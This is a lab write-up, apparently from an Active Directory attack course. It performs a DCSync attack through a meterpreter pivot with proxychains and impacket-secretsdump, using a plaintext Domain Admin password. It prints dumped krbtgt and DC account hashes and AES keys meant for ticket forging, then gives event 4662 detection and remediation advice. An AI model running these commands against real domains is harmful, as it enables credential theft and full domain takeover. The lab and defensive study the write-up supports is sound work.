# DCSync: Extracting the Domain Keys

**Task 7**
**Technique:** T1003.006 OS Credential Dumping: DCSync
**Attacker:** Kali `192.168.77.2` via the ws-19-win11 pivot · **DC:** ws08-dc `192.168.77.53` · **Credential used:** svc_backup (Domain Admin)

## Overview

DCSync abuses a legitimate feature rather than a bug. A Domain Admin holds the `DS-Replication-Get-Changes-All` right, which lets an account request any principal's secrets during directory replication. That right exists so domain controllers can keep each other in sync. Because recon showed `svc_backup` is a Domain Admin and Task 6 recovered its password, that credential can ask the DC to replicate every account's hashes, including `krbtgt`, without running any code on the DC. The only anomaly on the wire is a replication request (MS-DRSR) coming from a host that is not a domain controller.

## Steps

### 1. Pivot through the foothold

The request is sourced from the compromised workstation rather than from Kali directly. A route to the internal subnet was registered through the existing meterpreter session:

```
run autoroute -s 192.168.77.0/24
run autoroute -p
```

<img width="660" height="346" alt="autoroute registering a route to the 192.168.77.0/24 subnet through the meterpreter session" src="https://github.com/user-attachments/assets/4df03181-1b37-49b9-9c25-4fe1b377cdcc" />

**Lab note:** the lesson's primary path runs an impacket copy on the pivot, but impacket is not installed on the Windows workstation (`'impacket-secretsdump' is not recognized`). The Kali-side tool was then routed through the pivot instead, using a SOCKS proxy over the meterpreter session together with proxychains. The traffic still enters the network from the pivot's position, which is the point of the lateral-movement simulation.

The SOCKS proxy was started from the Metasploit console:

```
use auxiliary/server/socks_proxy
set SRVPORT 1080
set VERSION 5
run -j
```

<img width="489" height="246" alt="socks_proxy auxiliary module started on port 1080 in msfconsole" src="https://github.com/user-attachments/assets/03802bf5-9bc6-489b-bdf6-9e3ed9e99626" />

and proxychains was pointed at it (`/etc/proxychains4.conf`):

```
socks5 127.0.0.1 1080
```

### 2. Run DCSync through the pivot

`impacket-secretsdump` performs the DCSync, run from Kali and pushed through the pivot with proxychains. The `svc_backup` credential is what makes the replication request legitimate:

```
proxychains -q impacket-secretsdump 'ws08.local/svc_backup:trustno1!@192.168.77.53' -outputfile /tmp/dump
```

<img width="1257" height="811" alt="secretsdump running through proxychains and replicating the domain credential store (partial output)" src="https://github.com/user-attachments/assets/47c3031c-d0a9-4bcd-a0b9-224618e6a76a" />

**Lab note:** DCSync must run as `svc_backup`, the planted Domain Admin, not as the workstation's `NT AUTHORITY\SYSTEM`. The workstation machine account has no replication rights, so a DCSync from SYSTEM fails with `GetNCChanges: 0x000020f7`. Recon finding `svc_backup` in Domain Admins is exactly what turns a workstation foothold into total domain compromise. If secretsdump returns `KRB_AP_ERR_SKEW`, run it under `faketime` to align with the DC clock.

`-outputfile /tmp/dump` splits the results by type: `dump.ntds` holds the NTLM hashes for every domain account (the main DCSync output), `dump.ntds.kerberos` holds the Kerberos keys (AES256/AES128/DES), `dump.sam` is the DC's local SAM, and `dump.secrets` is LSA secrets.

### 3. Isolate the key lines

The lines needed for the later ticket attacks were pulled from the ntds files:

```
grep -E '^krbtgt|^WS08-DC\$|^svc_backup' /tmp/dump.ntds*
```

<img width="1142" height="349" alt="grep of the dump.ntds files showing the krbtgt, WS08-DC$ and svc_backup NTLM and Kerberos key lines" src="https://github.com/user-attachments/assets/00ea57e2-621f-4c5e-92fd-bbf40aaed755" />

## The keys and what they unlock

```
# NTLM hashes (dump.ntds), format name:RID:LM:NT:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:194b9b8917e7cbf0cd8dbbaeafd99d5c:::
WS08-DC$:1001:aad3b435b51404eeaad3b435b51404ee:14a4790a090a21e905b4cd11967b84dd:::
svc_backup:1107:aad3b435b51404eeaad3b435b51404ee:8d7d16aaca4ce189e04f3155e704fafe:::

# Kerberos keys (dump.ntds.kerberos)
krbtgt:aes256-cts-hmac-sha1-96:e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30
WS08-DC$:aes256-cts-hmac-sha1-96:6aeaff68357aea217ac90d7591c108a0ba45f679b9650fb511718b6674dff2f7
```

| Key | What it is | What it unlocks |
|---|---|---|
| `krbtgt` NT `194b9b89...` and AES256 `e6c098c6...` (RID 502) | The KDC's own signing key | Golden Ticket: forge any TGT, any identity (Task 8) |
| `WS08-DC$` NT `14a4790a...` and AES256 `6aeaff68...` (RID 1001) | The DC's machine account key | Silver Ticket: forge service tickets for the DC (Task 9) |
| `svc_backup` NT `8d7d16aa...` (RID 1107) | The Domain Admin account used for the dump | Pass-the-Hash: direct remote access (Task 12) |

**RID note:** a RID is the last part of an account's SID. RID 502 is always `krbtgt`, and RID 500 is the built-in Administrator, which is the value hard-coded into the forged PAC in Task 8. `svc_backup` is RID 1107 and the DC machine account is RID 1001.

**Forging note:** this KDC rejects RC4 for ticket use, so Task 8 and Task 9 forge with the AES256 keys above (`krbtgt` and `WS08-DC$`), not the RC4/NT hashes. Keep both forms recorded, but the AES256 keys are the ones that will actually work here.

## Why DCSync leaves no trace on the DC

DCSync runs no code on the domain controller. There is no agent, no file dropped, no service installed, and no process started on the DC. secretsdump simply issues the same MS-DRSR replication request that two domain controllers use to synchronize, and the DC answers it as normal directory business. To a casual observer the traffic is the directory doing its job, and there are no host-based artifacts to find on the DC at all. Detection has to come from the security log: event ID 4662 showing use of the replication rights (`DS-Replication-Get-Changes` / `-Get-Changes-All`, GUIDs `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2` and `89e95b76-444d-4c62-991a-0facbeda640c`) originating from a host that is not a domain controller.

## Remediation

- **Monitor event ID 4662** for replication-rights usage with the replication GUIDs from any host that is not a domain controller.
- **Tier administration** so Domain Admin credentials are never exposed on workstations, and only legitimate DCs perform replication.
- **Treat any Domain Admin credential as already-compromised material.** Rotate it, and because the `krbtgt` key may already be copied, rotate `krbtgt` twice when compromise is suspected (Task 14).
- **Remove SPNs from privileged accounts** so a Domain Admin like `svc_backup` cannot be kerberoasted into this position in the first place.
